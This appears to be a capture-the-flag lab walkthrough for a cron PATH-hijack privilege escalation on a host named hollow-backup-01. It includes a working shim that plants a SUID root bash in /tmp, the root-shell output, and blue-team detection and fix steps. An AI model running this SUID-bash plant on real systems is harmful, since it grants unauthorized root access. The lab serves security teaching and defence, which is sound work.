# C02 · Station D — Cron PATH Hijack · ★★☆☆

> **Chapter:** [[Chapter-02-Overview]] · **Previous:** [[C02-Station-C-Writable-Drop-Dir]] · **Next:** [[C02-Station-E-Tar-Wildcard-Injection]]
> **Host:** `hollow-backup-01` · **Target:** `/usr/local/sbin/health-report.sh` (root cron, PATH-rigged)
> **In one line:** Root's cron sets its own `PATH` with a world-writable directory **first**, then calls `df` by bare name. The shell walks PATH left-to-right and runs **our** `df` from the writable directory — as root.

> **Jargon kit — skim this once:**
> - **PATH** — a colon-separated list of directories the shell searches, in order, when you type a command with no slash in it. First match wins.
> - **Bare command vs absolute path** — `df` is bare (no `/`); `/usr/bin/df` is absolute. Only bare names trigger a PATH search.
> - **Crontab env-var line** — a `NAME=value` line (e.g. `PATH=...`) at the top of a cron file. It's not a job; it sets environment variables for every job below it in that same file.
> - **CWE-426 (Untrusted Search Path)** — the bug class: a privileged process trusts PATH, and some directory on PATH is one the attacker can write to.
> - **Shim** — a stand-in file planted on PATH to intercept a bare command before the real one is reached.

The **cron cousin** of [[C01-Station-C-PATH-Hijack]] — same root cause (CWE-426), different trigger. In Chapter 01 you ran a SUID binary that called a bare command; here, root's cron runs the bare command on a one-minute timer. You plant the shim, you wait. This station is also [[C04-Station-B-Cron-PATH]] in the PATH chapter.

---

## 1. Mission brief

Hollow's maintenance team added a one-minute disk-health cron and "hardened" it by giving the job its own PATH. The problem: the first directory on that PATH is world-writable. You never touch the script, you never touch the schedule — you drop a file called `df` into the writable directory that already sits first on root's PATH, and on the next tick the shell picks it up instead of the real `df`. Root runs your code.

---

## 2. Recon

### 2.1 What runs on a schedule, as whom?

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-health
PATH=/opt/maint/bin:/usr/bin:/bin
* * * * * root /usr/local/sbin/health-report.sh
```

Two lines, two roles:

- Line 1 is a **crontab env-var line** — not a job, but a `PATH=...` assignment that becomes the PATH of every job below it in this file.
- Line 2 is the job itself: every minute, as `root`, run `health-report.sh`.

The schedule file is root-owned `0644`:

```bash
labuser1@target-cron:~$ ls -la /etc/cron.d/rtr-health
-rw-r--r-- 1 root root ... /etc/cron.d/rtr-health
```

You can't edit it. Read what it runs:

```bash
labuser1@target-cron:~$ cat /usr/local/sbin/health-report.sh
#!/bin/bash
# disk health report -- runs as root via cron
df -h > /var/log/rtr/disk.log 2>&1

labuser1@target-cron:~$ ls -la /usr/local/sbin/health-report.sh
-rwxr-xr-x 1 root root ... /usr/local/sbin/health-report.sh
```

Script is `0755`, root-owned. Beginners stop here. But look at that `df`: no slash. That's a **bare command** — the shell will look it up through PATH at run time. And PATH was set two lines earlier, in cron's own file.

### 2.2 Who owns the first directory on that PATH?

```bash
labuser1@target-cron:~$ ls -ld /opt/maint/bin
drwxrwxrwx 2 root root 4096 ... /opt/maint/bin
```

Mode `0777`. Nine `rwx` in a row means owner + group + anybody-on-the-box can create, rename, and delete entries inside. The directory is still root-owned, but **you can drop files into it.** And it sits *first* on the cron job's PATH.

Confirm the real `df` is further down that PATH:

```bash
labuser1@target-cron:~$ which df
/usr/bin/df
```

`/usr/bin/df` is the second entry on the cron PATH. First match wins — you own first.

The bug in one line:

> **Root's cron is about to run `df` (bare name) with `PATH=/opt/maint/bin:/usr/bin:/bin`, and `/opt/maint/bin` is mode 0777.**

---

## 3. The flaw

**The cron entry sets `PATH` with a world-writable directory first, and the job calls `df` by bare name — so the shell picks *our* `df` before the real one, running it as root.**

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>cron parses rtr-health</b><br/>PATH=/opt/maint/bin:...<br/>then fires the job as root"] --> B["<b>health-report.sh</b><br/>runs as root"]
    B --> C{"bash sees <b>df -h ...</b><br/>bare name → PATH lookup"}
    C -->|"first entry on PATH<br/>is /opt/maint/bin"| D["<b>/opt/maint/bin/df</b><br/>YOUR shim runs as root"]
    D --> E["cp /bin/bash /tmp/rootbash<br/>chmod 6777 /tmp/rootbash"]
    E -->|"you run it"| F["/tmp/rootbash -p<br/><b>→ root shell</b>"]
    style C fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style D fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style F fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

### The surprise, side-by-side

```bash
# BEFORE — your normal interactive shell
labuser1@target-cron:~$ which df
/usr/bin/df

# AFTER — pretend you were cron for a second: put /opt/maint/bin first on PATH
labuser1@target-cron:~$ PATH=/opt/maint/bin:$PATH which df
/opt/maint/bin/df         # ← once a file called 'df' exists there, it wins
```

Cron is permanently the "after" case. The PATH it hands to `health-report.sh` already has `/opt/maint/bin` first; the moment a file called `df` exists in that directory, root's `df` becomes yours.

### Full commands

**One shim + one chmod.** That's it.

```bash
# 1. Write the shim
cat > /opt/maint/bin/df <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF

# 2. Make it executable
chmod +x /opt/maint/bin/df
```

Why each piece:

| Command / token | Purpose |
|---|---|
| `cat > /opt/maint/bin/df <<'EOF' ... EOF` | Create a file named `df` in the PATH-writable directory, content from the heredoc. |
| Single-quoted `'EOF'` | Suppress shell expansion inside the heredoc — `$VAR` and backticks stay literal. |
| `#!/bin/bash` | Shebang. When the kernel execs this file it launches bash to run it. |
| `cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash` | The universal SUID-bash primitive — see [[C02-Station-A-Writable-Cron-Script]] §4 for the digit-by-digit breakdown of `6777` and why `-p` matters. |
| `chmod +x` | Adds the execute bit for owner, group, and other. Bash's PATH walk calls `execve`, which skips files without it. |

Verify the plant:

```bash
labuser1@target-cron:~$ ls -la /opt/maint/bin/df
-rwxr-xr-x 1 labuser1 labuser1 67 ... /opt/maint/bin/df
```

Owner is `labuser1` — that's fine. The owner of the *shim* doesn't matter. What matters is that bash is willing to execute the file (it is: `+x` is set) and that PATH finds it before `/usr/bin/df` (it does: `/opt/maint/bin` is first).

### Collect

```bash
labuser1@target-cron:~$ sleep 65                     # wait for the next minute tick
labuser1@target-cron:~$ ls -la /tmp/rootbash
-rwsrwsrwx 1 root root 1446024 ... /tmp/rootbash     # owner root, setuid+setgid on

labuser1@target-cron:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

`-p` is non-negotiable — without it, bash notices `euid != ruid` on startup and resets EUID back to 1000. Deep-dive in [[C02-Station-A-Writable-Cron-Script]] §4.

---

## 5. Why it works

**One-line mechanic:** The script calls `df` with no slash, so the shell walks PATH left-to-right and runs the first match — and the cron entry put a writable directory first.

Four facts stack:

1. **A crontab env-var line applies to every job below it in the same file.** `PATH=/opt/maint/bin:/usr/bin:/bin` becomes the PATH of every subsequent job in `/etc/cron.d/rtr-health`. The cron daemon exports it into the job's environment before the `fork()`+`execve` that starts the job.
2. **The script inherits that PATH.** `#!/bin/bash` launches bash with the environment cron set up. Bash does **not** reset PATH on startup — it uses what its parent passed.
3. **Bare commands are resolved via PATH.** Seeing `df` with no slash, bash walks PATH left-to-right, `stat`s `dir/df` in each directory, and `execve`s the first file it finds. First hit here: `/opt/maint/bin/df` — your shim.
4. **Child processes inherit the parent's UID.** cron is root → bash is root → your shim is root → the `cp` and `chmod` inside the shim run as root. The resulting `/tmp/rootbash` is root-owned, so its setuid bit is meaningful (setuid on a file you own would only ever elevate to … you).

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | heredoc writes `/opt/maint/bin/df`; `chmod +x`. |
| 0–60s | cron (as root) | sleeps until the next minute boundary. |
| 60s | cron (as root) | reads `/etc/cron.d/rtr-health`; exports `PATH=/opt/maint/bin:...`; `fork()`+`execve bash health-report.sh`. |
| 60s | bash (as root) | parses `df -h ...`; PATH walk finds `/opt/maint/bin/df` first; `execve` it. |
| 60s | your shim (as root) | `cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash`. |
| 61s | labuser1 | `/tmp/rootbash -p; cat /root/flag.txt` → `R2R{…}`. |

The whole trick is in the PATH walk at T=60s. Every other beat is mechanical.

---

## 6. Pitfalls

1. **The shim must be executable.** Bash's PATH walk calls `execve`, which fails on a file without the execute bit — PATH would skip it and reach `/usr/bin/df` next. `chmod +x` is not optional. If your plant seems to do nothing, start here.
2. **The shim doesn't need setuid itself.** The shim runs as root because its *caller* (cron's bash) is root. Setuid on the shim would do nothing useful — SUID elevates to the *file owner*, which is `labuser1`. Leave setuid off the shim; let the shim set setuid *on* `/tmp/rootbash` instead.
3. **`LD_PRELOAD` won't rescue a broken plant.** Tempting when things fail silently, but the dynamic linker scrubs `LD_PRELOAD` and `LD_LIBRARY_PATH` from the environment on any setuid exec (the kernel sets `AT_SECURE=1`). If `/tmp/rootbash -p` doesn't give `euid=0`, your shim didn't run — check `/var/log/rtr/disk.log` for errors (missing shebang, bad line endings, no `+x`) and fix the shim.
4. **The classic rootbash pitfalls still apply** — `/tmp` is sticky-bit, so you can't `rm` a root-owned `/tmp/rootbash` as `labuser1`; don't pre-create `/tmp/rootbash` or `cp` will drop a file *inside* it; a stale `/tmp/rootbash` from an earlier station lies about which station just fired. All covered in [[C02-Station-A-Writable-Cron-Script]] §6.
5. **`-p` on rootbash.** Without `-p`, bash resets EUID → RUID on startup and you fall back to `labuser1`. Always `-p`.
6. **Your shim fires every minute.** Once planted, cron re-runs it on every tick — `/tmp/rootbash` keeps getting re-written. Harmless but loud. Clean up from your rootbash:
   ```bash
   /tmp/rootbash -p -c 'rm -f /tmp/rootbash /opt/maint/bin/df'
   ```

---

## 7. Blue team: detect

**Find world-writable directories sitting on a cron PATH:**

```bash
for p in $(grep -hE '^PATH=' /etc/crontab /etc/cron.d/* 2>/dev/null \
            | cut -d= -f2- | tr ':' '\n' | sort -u); do
  [ -d "$p" ] && find "$p" -maxdepth 0 -perm -0002 \
                     -printf '%M %u:%g %p\n'
done
```

Pulls every `PATH=` line from the system crontab and its drop-ins, splits on `:`, keeps directories that have the other-write bit set (`-perm -0002`). Any match is a Station D waiting to happen.

**Grep cron-run scripts for bare commands:**

```bash
grep -RhE '^[^#]*\s(/[^ ]+)' /etc/crontab /etc/cron.d 2>/dev/null \
  | awk '{for (i=1;i<=NF;i++) if ($i ~ /^\//) print $i}' \
  | sort -u \
  | xargs -r grep -HnE '(^|[[:space:]|&;])(df|ps|gzip|tar|systemctl|service)([[:space:]]|$)' 2>/dev/null
```

Pulls every absolute path mentioned in a crontab, then grep those scripts for lines that start a word with a known bare tool name (`df`, `ps`, `gzip`, `tar`, `systemctl`, `service`) rather than an absolute path. Each hit is a script that needs an audit.

**Runtime (auditd) — any `execve` of a binary under `/opt/maint/bin` with `euid=0` is a strong signal:**

```
-a always,exit -F arch=b64 -S execve -F euid=0 -F dir=/opt/maint/bin -k rtr_cron_path_hijack
-w /opt/maint/bin -p wa -k rtr_cron_path_hijack
```

Note the field is `dir=`, not `path=`. Auditd's `path` matches the syscall's path argument exactly; since `/opt/maint/bin` is a directory, no `execve` is ever called with that literal path. `dir=/opt/maint/bin` matches any file execve'd anywhere inside that subtree — what you want. The `-w` watch also catches the **plant** step, not just the exec. Filter with `ausearch -k rtr_cron_path_hijack`.

---

## 8. Blue team: fix

**Immediate — lock the directory:**

```bash
chown root:root /opt/maint/bin
chmod 0755 /opt/maint/bin
```

Owner `root`, group `root`, other `r-x`: only root can create files inside, and the PATH entry becomes safe.

**Structural — fix the class, not just this directory:**

- **Keep cron PATH minimal and root-owned.** Replace with `PATH=/usr/local/sbin:/usr/sbin:/usr/bin:/sbin:/bin`. Every directory on it must be `root:root 0755` or stricter. A privileged PATH is a trust chain — don't hand links of it to service accounts.
- **Call externals by absolute path inside scripts.** `df` → `/usr/bin/df`. Grep every cron-run script for bare names (`df`, `ps`, `gzip`, `tar`, `systemctl`, `service`) and replace them.
- **Reset PATH at the top of the script.** Defence in depth: `PATH=/usr/sbin:/usr/bin:/sbin:/bin` as the first line of `health-report.sh` makes a future regression harmless.
- **CI / monitoring rule.** No directory on a `PATH=` line in `/etc/cron.d/*` may be group- or other-writable, and no cron-run script may call a bare command. Both are one-liners; wire them into the nightly compliance job.

---

## 9. What you learned

- **PATH lookup is first-match, left-to-right.** Every shell bare-command resolution — cron or interactive, SUID or not — walks PATH in order and runs the first file it finds. A writable directory anywhere *before* the real tool's directory owns that name. Same root cause as [[C01-Station-C-PATH-Hijack]] (CWE-426); different trigger (cron tick vs you running a SUID binary).
- **A narrow PATH is not hardening if the first directory is writable.** The admin who wrote `PATH=/opt/maint/bin:/usr/bin:/bin` thought they were being careful — "only these three directories, not the user's." The *order* and *perms* matter more than the length.
- **Trust flows into every input of a privileged process.** The script ([[C02-Station-A-Writable-Cron-Script]]), its sourced config ([[C02-Station-B-Writable-Sourced-Config]]), its drop directory ([[C02-Station-C-Writable-Drop-Dir]]), the PATH it inherits (this station), the filenames its wildcards expand to ([[C02-Station-E-Tar-Wildcard-Injection]]). Audit every input, not just the file at the end of the command field.
- **The payload is universal, the trigger is per-station.** `cp /bin/bash /tmp/rootbash && chmod 6777`, then `/tmp/rootbash -p`. Every cron station and most SUID stations end the same way. See [[C02-Station-A-Writable-Cron-Script]] §4 for the digit-by-digit.
- **The defender question that unlocks the whole lab:** *who can write what root trusts?* Not just files — directories, PATHs, library search paths, config includes, drop-ins, wildcard targets. Carry that question into every chapter.

Next: [[C02-Station-E-Tar-Wildcard-Injection]] — same ending (`rootbash -p`), but the writable thing is a *data directory* whose filenames become `tar` arguments. Filenames can be code too.
